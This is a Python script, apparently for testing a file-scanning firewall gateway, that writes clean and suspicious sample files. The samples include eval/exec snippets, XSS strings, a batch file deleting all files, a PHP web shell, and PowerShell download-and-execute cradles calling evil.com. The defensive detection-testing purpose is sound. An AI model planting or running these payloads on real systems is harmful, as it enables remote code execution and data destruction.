#!/usr/bin/env python
"""
Test Files Generator for Firewall Gateway
Creates various test files to validate the security scanning pipeline
"""

import os
import zipfile
import base64
import struct
from pathlib import Path

# Test files directory
TEST_DIR = Path(__file__).parent / 'test_files'
TEST_DIR.mkdir(exist_ok=True)

print(f"Creating test files in: {TEST_DIR}")

# 1. Clean text file
clean_txt = TEST_DIR / 'clean_document.txt'
clean_txt.write_text("""
This is a clean text document.
It contains no malicious content.
Just regular text for testing purposes.
""")
print(f"✓ Created: {clean_txt.name}")

# 2. Suspicious Python script
suspicious_py = TEST_DIR / 'suspicious_script.py'
suspicious_py.write_text("""
import os
import base64

# This script contains suspicious patterns
user_input = input("Enter code: ")
eval(user_input)  # Dangerous: arbitrary code execution

# Another suspicious pattern
exec(base64.b64decode("cHJpbnQoJ2hlbGxvJyk="))

# Shell command execution
os.system("whoami")
""")
print(f"✓ Created: {suspicious_py.name}")

# 3. Suspicious JavaScript
suspicious_js = TEST_DIR / 'suspicious_script.js'
suspicious_js.write_text("""
// Suspicious JavaScript patterns
function runCode(code) {
    eval(code);  // Dangerous
}

var malicious = new Function("return this")();

document.write("<script>alert('xss')</script>");

// Redirect attack
window.location = "http://evil.com";
""")
print(f"✓ Created: {suspicious_js.name}")

# 4. ZIP with dangerous files
zip_path = TEST_DIR / 'archive_with_exe.zip'
with zipfile.ZipFile(zip_path, 'w') as zf:
    zf.writestr('readme.txt', 'This is a readme file.')
    zf.writestr('document.pdf', '%PDF-1.4 fake pdf content')
    zf.writestr('malware.exe', 'MZ fake executable header')
    zf.writestr('script.bat', '@echo off\ndel /f /q *.*')
print(f"✓ Created: {zip_path.name}")

# 5. Clean ZIP
clean_zip = TEST_DIR / 'clean_archive.zip'
with zipfile.ZipFile(clean_zip, 'w') as zf:
    zf.writestr('document.txt', 'Safe text content')
    zf.writestr('notes.md', '# Meeting Notes\n\n- Item 1\n- Item 2')
print(f"✓ Created: {clean_zip.name}")

# 6. Nested archive (ZIP bomb warning trigger)
nested_zip = TEST_DIR / 'nested_archive.zip'
inner_zip = TEST_DIR / '_inner.zip'
with zipfile.ZipFile(inner_zip, 'w') as zf:
    zf.writestr('data.txt', 'Inner archive data')
with zipfile.ZipFile(nested_zip, 'w') as zf:
    zf.write(inner_zip, 'inner.zip')
inner_zip.unlink()
print(f"✓ Created: {nested_zip.name}")

# 7. Text file with script injection
script_injection = TEST_DIR / 'text_with_script.txt'
script_injection.write_text("""
Welcome to our website!

<script>alert('XSS Attack!')</script>

Here is more content.
<img src="x" onerror="javascript:alert('xss')">
""")
print(f"✓ Created: {script_injection.name}")

# 8. Create a minimal PNG image (1x1 red pixel)
png_path = TEST_DIR / 'clean_image.png'
# Minimal PNG file (1x1 red pixel)
png_data = bytes([
    0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A,  # PNG signature
    0x00, 0x00, 0x00, 0x0D,  # IHDR length
    0x49, 0x48, 0x44, 0x52,  # IHDR
    0x00, 0x00, 0x00, 0x01,  # width: 1
    0x00, 0x00, 0x00, 0x01,  # height: 1
    0x08, 0x02,              # bit depth: 8, color type: 2 (RGB)
    0x00, 0x00, 0x00,        # compression, filter, interlace
    0x90, 0x77, 0x53, 0xDE,  # CRC
    0x00, 0x00, 0x00, 0x0C,  # IDAT length
    0x49, 0x44, 0x41, 0x54,  # IDAT
    0x08, 0xD7, 0x63, 0xF8, 0xCF, 0xC0, 0x00, 0x00,  # compressed data
    0x01, 0x01, 0x01, 0x00,  # CRC placeholder
    0x00, 0x00, 0x00, 0x00,  # IEND length
    0x49, 0x45, 0x4E, 0x44,  # IEND
    0xAE, 0x42, 0x60, 0x82,  # CRC
])
png_path.write_bytes(png_data)
print(f"✓ Created: {png_path.name}")

# 9. Image with appended data (steganography indicator)
stego_image = TEST_DIR / 'image_with_hidden_data.png'
hidden_content = png_data + b'\n\n---HIDDEN DATA---\n' + b'PK\x03\x04' + b'This is hidden ZIP data appended after the image end marker'
stego_image.write_bytes(hidden_content)
print(f"✓ Created: {stego_image.name}")

# 10. File with wrong extension (MIME mismatch)
mismatch_file = TEST_DIR / 'fake_image.png'
mismatch_file.write_text('This is actually a text file pretending to be a PNG image!')
print(f"✓ Created: {mismatch_file.name}")

# 11. PHP web shell pattern
webshell_php = TEST_DIR / 'webshell.php'
webshell_php.write_text("""<?php
// Simulated web shell patterns (for detection testing only)
eval($_POST['cmd']);
system($_GET['exec']);
shell_exec($_REQUEST['command']);
?>""")
print(f"✓ Created: {webshell_php.name}")

# 12. PowerShell download cradle pattern
powershell_script = TEST_DIR / 'malicious.ps1'
powershell_script.write_text("""
# PowerShell download patterns (for detection testing)
Invoke-WebRequest -Uri "http://evil.com/malware.exe" -OutFile "C:\\temp\\malware.exe"
IEX(Invoke-WebRequest -Uri "http://evil.com/script.ps1")
(New-Object Net.WebClient).DownloadString("http://evil.com/payload")
""")
print(f"✓ Created: {powershell_script.name}")

print(f"\n✓ All test files created in: {TEST_DIR}")
print("\nTest files summary:")
print("-" * 50)
print("Clean files:")
print("  - clean_document.txt")
print("  - clean_archive.zip")
print("  - clean_image.png")
print("\nSuspicious files (should trigger warnings):")
print("  - suspicious_script.py (code analysis)")
print("  - suspicious_script.js (code analysis)")
print("  - archive_with_exe.zip (dangerous files)")
print("  - nested_archive.zip (nested archive)")
print("  - text_with_script.txt (script injection)")
print("  - image_with_hidden_data.png (steganography)")
print("  - fake_image.png (MIME mismatch)")
print("  - webshell.php (signature match)")
print("  - malicious.ps1 (signature match)")
